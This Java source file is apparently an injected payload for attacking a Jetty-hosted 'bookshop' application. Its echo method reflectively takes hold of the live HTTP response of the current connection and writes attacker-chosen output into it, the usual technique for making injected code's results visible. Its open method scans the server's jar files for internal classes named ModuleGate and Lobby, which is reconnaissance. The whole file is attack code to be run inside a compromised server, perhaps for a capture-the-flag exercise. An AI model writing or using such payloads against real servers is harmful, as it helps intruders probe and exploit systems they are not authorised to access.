import java.util.zip.*;
import java.nio.file.*;

public class FindClass {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    String[] jars = {"/opt/bookshop/cc.jar", "/opt/bookshop/random.jar", "/opt/bookshop/lobby.jar", "/opt/bookshop/reflect.jar"};
    for (String j : jars) {
      try (ZipFile z = new ZipFile(j)) {
        z.stream().filter(e -> e.getName().contains("ModuleGate") || e.getName().contains("Lobby")).forEach(e -> sb.append(j).append(" : ").append(e.getName()).append("\n"));
      } catch (Exception e) { sb.append(j).append(" ERR\n"); }
    }
    echo(sb.toString());
  }
}
